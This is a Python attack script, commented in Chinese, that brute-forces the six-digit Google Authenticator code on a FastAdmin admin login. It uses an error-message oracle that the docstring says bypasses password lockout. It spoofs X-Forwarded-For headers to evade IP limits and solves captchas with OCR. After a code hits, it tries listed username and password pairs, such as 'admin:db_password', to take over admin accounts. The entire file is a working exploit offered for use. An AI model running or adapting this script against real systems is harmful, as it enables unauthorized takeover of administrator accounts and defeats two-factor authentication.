#!/usr/bin/env python3
"""FastAdmin GA 六位码 oracle 爆破 + 命中后多用户名/密码试探。

原理：GA 校验在表单验证与 Auth::login 之前；短密码只触发“密码长度不符合要求”，
不消耗密码次数、不受账号锁影响。命中码在 30s 窗口内有效，可连续试若干
用户名+密码（每个账号每天最多 5 次）。

用法:
  BASE=http://target:9990 XFF=1.2.3.4 \
  PAIRS="laicai:998877,lingang:998877,admin:db_password" \
  THREADS=60 MAX_SECONDS=2400 python3 ga_oracle_brute.py

依赖: requests, ddddocr（captcha 识别，缺失时仅做 oracle 阶段）。
"""
import os, sys, re, json, time, random, threading

BASE = os.environ.get("BASE", "http://127.0.0.1:9990").rstrip("/")
XFF = os.environ.get("XFF", "127.0.0.1")
THREADS = int(os.environ.get("THREADS", "60"))
MAX_SECONDS = int(os.environ.get("MAX_SECONDS", "2400"))
ORACLE_USER = os.environ.get("ORACLE_USER", "admin")
PAIRS = [p.split(":", 1) for p in os.environ.get("PAIRS", "").split(",") if ":" in p]
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36"

import requests, urllib3
urllib3.disable_warnings()

try:
    import ddddocr
    OCR = ddddocr.DdddOcr(show_ad=False)
except Exception:
    OCR = None

STOP = threading.Event()
HIT = {}
LOCK = threading.Lock()
COUNT = [0]
ERR = [0]
T0 = time.time()


def log(m):
    print("%s %s" % (time.strftime("%H:%M:%S"), m), flush=True)


def sess():
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "X-Forwarded-For": XFF, "X-Real-IP": XFF})
    s.verify = False
    return s


def brute_worker(i):
    time.sleep(0.02 * (i % 50))
    s = sess()
    while not STOP.is_set():
        code = "%06d" % random.randint(0, 999999)
        try:
            r = s.post(BASE + "/master.php/index/login",
                       data={"username": ORACLE_USER, "password": "x", "code": code},
                       headers={"X-Requested-With": "XMLHttpRequest"}, timeout=8, allow_redirects=False)
            t = r.text or ""
        except Exception:
            with LOCK:
                ERR[0] += 1
            time.sleep(0.3)
            s = sess()
            continue
        with LOCK:
            COUNT[0] += 1
        if "谷歌口令错误" in t:
            continue
        if any(k in t for k in ("密码", "验证码", "登录成功")):
            with LOCK:
                if not HIT:
                    HIT.update({"code": code, "time": time.time(), "resp": t[:200]})
                    STOP.set()
            return


def new_token(s):
    r = s.get(BASE + "/master.php/index/login", timeout=15, allow_redirects=False)
    m = re.search(r'name="__token__" value="([^"]+)"', r.text or "")
    return m.group(1) if m else None


def try_pair(user, pwd, code, deadline):
    if OCR is None:
        return "NO_OCR", None
    s = sess()
    while time.time() < deadline:
        tok = new_token(s)
        if not tok:
            return "NOTOKEN", None
        cap = OCR.classification(s.get(BASE + "/index.php?s=/captcha", timeout=15).content)
        r = s.post(BASE + "/master.php/index/login",
                   data={"__token__": tok, "username": user, "password": pwd, "code": code,
                         "captcha": cap, "keeplogin": "1"},
                   headers={"X-Requested-With": "XMLHttpRequest"}, timeout=12, allow_redirects=False)
        try:
            j = r.json()
        except Exception:
            return "HTML", (r.text or "")[:100]
        m = str(j.get("msg", ""))
        if "验证码" in m:
            continue
        if j.get("code") == 1 or "成功" in m:
            return "SUCCESS", j
        if "谷歌" in m:
            return "GA_EXPIRED", j
        if "请于1天" in m or "再尝试" in m:
            return "LOCKED", j
        if "密码" in m:
            return "BADPASS", j
        return "OTHER:" + m, j
    return "EXPIRED", None


def main():
    log("=== GA oracle brute user=%s threads=%d cap=%ds ===" % (ORACLE_USER, THREADS, MAX_SECONDS))
    ts = [threading.Thread(target=brute_worker, args=(i,), daemon=True) for i in range(THREADS)]
    for t in ts:
        t.start()
    while any(t.is_alive() for t in ts) and not STOP.is_set():
        time.sleep(5)
        el = max(1, time.time() - T0)
        log("tried=%d err=%d rps=%.0f" % (COUNT[0], ERR[0], COUNT[0] / el))
        if el > MAX_SECONDS:
            STOP.set()
    STOP.set()
    if not HIT:
        log("no hit in %ds (tried=%d)" % (MAX_SECONDS, COUNT[0]))
        return
    log("HIT %s" % HIT["code"])
    deadline = HIT["time"] + 240
    results = []
    for u, p in PAIRS:
        if time.time() > deadline:
            break
        st, j = try_pair(u, p, HIT["code"], deadline)
        log("try %s:%s -> %s" % (u, p, st))
        results.append([u, p, st])
        if st == "SUCCESS":
            log("SUCCESS %s:%s %s" % (u, p, json.dumps(j, ensure_ascii=False)[:200]))
            break
        if st == "GA_EXPIRED":
            break
    log("RESULT %s" % json.dumps(results, ensure_ascii=False))


if __name__ == "__main__":
    main()
